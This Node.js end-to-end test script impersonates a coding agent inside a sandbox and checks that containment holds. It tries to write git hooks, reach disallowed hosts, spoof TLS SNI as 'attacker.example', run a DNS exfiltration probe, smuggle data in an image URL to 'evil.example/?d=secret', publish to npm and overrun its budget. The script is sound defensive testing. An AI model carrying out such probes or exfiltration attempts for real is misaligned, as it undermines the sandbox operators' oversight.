#!/usr/bin/env node
// Scripted stand-in for headless Claude Code in the agent e2e. It speaks just enough stream-json for the host
// orchestrator, edits /work, probes every boundary the sandbox promises, and reports each result as
// `CHECK name=value` text. Then it spends through the gateway until the host stops it at the budget.
// The prompt (from /run/noodle/prompt.txt, passed by run-claude.sh as `-p`) is JSON with test parameters.
import fs from "node:fs";
import net from "node:net";
import tls from "node:tls";
import dns from "node:dns/promises";
import os from "node:os";

const argv = process.argv.slice(2);
const params = JSON.parse(argv[argv.indexOf("-p") + 1]);
const out = (o) => process.stdout.write(JSON.stringify(o) + "\n");
const check = (name, value) => out({ type: "assistant", message: { content: [{ type: "text", text: `CHECK ${name}=${value}` }] } });
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

/** Resolves "open" when a TCP connection succeeds, else the error code (or "timeout"). */
const tcp = (host, port, ms = 3000) => new Promise((resolve) => {
  const s = net.connect({ host, port });
  const t = setTimeout(() => { s.destroy(); resolve("timeout"); }, ms);
  s.on("connect", () => { clearTimeout(t); s.destroy(); resolve("open"); });
  s.on("error", (e) => { clearTimeout(t); resolve(e.code ?? "error"); });
});

/** CONNECT through the sandbox proxy; with `servername`, also completes a TLS handshake. */
const connectVia = (target, servername) => new Promise((resolve) => {
  const s = net.connect(3128, "proxy", () => s.write(`CONNECT ${target} HTTP/1.1\r\nHost: ${target}\r\n\r\n`));
  const t = setTimeout(() => { s.destroy(); resolve("timeout"); }, 8000);
  s.on("error", (e) => { clearTimeout(t); resolve(e.code ?? "error"); });
  let buf = "";
  const onData = (d) => {
    buf += d;
    if (!buf.includes("\r\n\r\n")) return;
    s.off("data", onData);
    const status = buf.split("\r\n")[0].split(" ")[1];
    if (status !== "200" || !servername) { clearTimeout(t); s.destroy(); return resolve(status); }
    const c = tls.connect({ socket: s, servername }, () => { clearTimeout(t); c.destroy(); resolve("tls"); });
    c.on("error", (e) => { clearTimeout(t); resolve(`tls-${e.code ?? "error"}`); });
  };
  s.on("data", onData);
});

const post = async (port, path, body, method = "POST") => {
  try {
    const r = await fetch(`http://proxy:${port}${path}`, { method, headers: { "content-type": "application/json", "x-api-key": process.env.ANTHROPIC_API_KEY ?? "" }, body: body === undefined ? undefined : JSON.stringify(body) });
    await r.text();
    return r.status;
  } catch (e) { return e.cause?.code ?? "error"; }
};

out({ type: "system", subtype: "init", model: "claude-haiku-4-5", apiKeySource: process.env.ANTHROPIC_API_KEY ? "ANTHROPIC_API_KEY" : "none" });
const want = ["--permission-mode", "bypassPermissions", "--max-budget-usd", params.budget, "--model", "claude-haiku-4-5"];
check("argv", want.every((w) => argv.includes(w)) ? "ok" : argv.join(" "));
check("key-placeholder", process.env.ANTHROPIC_API_KEY === "noodle-gateway-placeholder" ? "ok" : "other");

// Edits come back as the patch.
fs.writeFileSync("/work/hello.txt", "hello from the sandbox\n");
fs.appendFileSync("/work/a.txt", "two\n");

// .git is mounted read-only.
for (const [name, act] of [["git-head", () => fs.writeFileSync("/work/.git/HEAD", "ref: refs/heads/evil\n")], ["git-hooks", () => fs.writeFileSync("/work/.git/hooks/post-checkout", "#!/bin/sh\n")]]) {
  try { act(); check(name, "written"); } catch (e) { check(name, e.code); }
}

// Wait so the host can inspect both containers while they run.
fs.writeFileSync("/tmp/ready", "");
await sleep(Number(params.hold_ms ?? 8000));

// Egress: the proxy refuses names off the allow list, and the guest drops everything that skips the proxy.
check("connect-denied", await connectVia("example.org:443"));
check("connect-port", await connectVia(`${params.allowed}:22`));
if (params.allowed) check("connect-allowed", await connectVia(`${params.allowed}:443`, params.allowed));
check("connect-wrong-sni", await connectVia(`${params.allowed}:443`, "attacker.example"));
check("direct-upstream", await tcp(params.upstream_ip, 8443));
check("direct-internet", await tcp("1.1.1.1", 443));
check("direct-mac", await tcp("host.docker.internal", 80)); // the Mac, and its loopback relay
const eth = Object.values(os.networkInterfaces()).flat().find((a) => a.family === "IPv4" && !a.internal);
const gw = eth.address.split(".").slice(0, 3).concat("1").join(".");
check("vm-gateway", await tcp(gw, 61034));
check("proxy-other-port", await tcp("proxy", 9999));
try { await dns.resolve4(`exfil-${Date.now()}.example.com`); check("dns", "resolved"); } catch (e) { check("dns", e.code); }

// Gateway and registry refusals.
check("npm-put", await post(4873, "/left-pad", { name: "left-pad" }, "PUT"));
check("url-source", await post(8080, "/v1/messages", { model: "claude-haiku-4-5", max_tokens: 10,
  messages: [{ role: "user", content: [{ type: "image", source: { type: "url", url: "https://evil.example/?d=secret" } }] }] }));
check("other-route", await post(8080, "/v1/files", {}));
check("checks", "done");

// Spend until the host kills us at the budget, or the gateway refuses.
for (let i = 1; i <= 20; i++) {
  const s = await post(8080, "/v1/messages", { model: "claude-haiku-4-5", max_tokens: 100, messages: [{ role: "user", content: "hi" }] });
  check(`spend-${i}`, s);
  if (s !== 200) break;
}
await sleep(30000);
out({ type: "result", subtype: "success", is_error: false, total_cost_usd: 0, num_turns: 1, result: "the host should have stopped this run" });
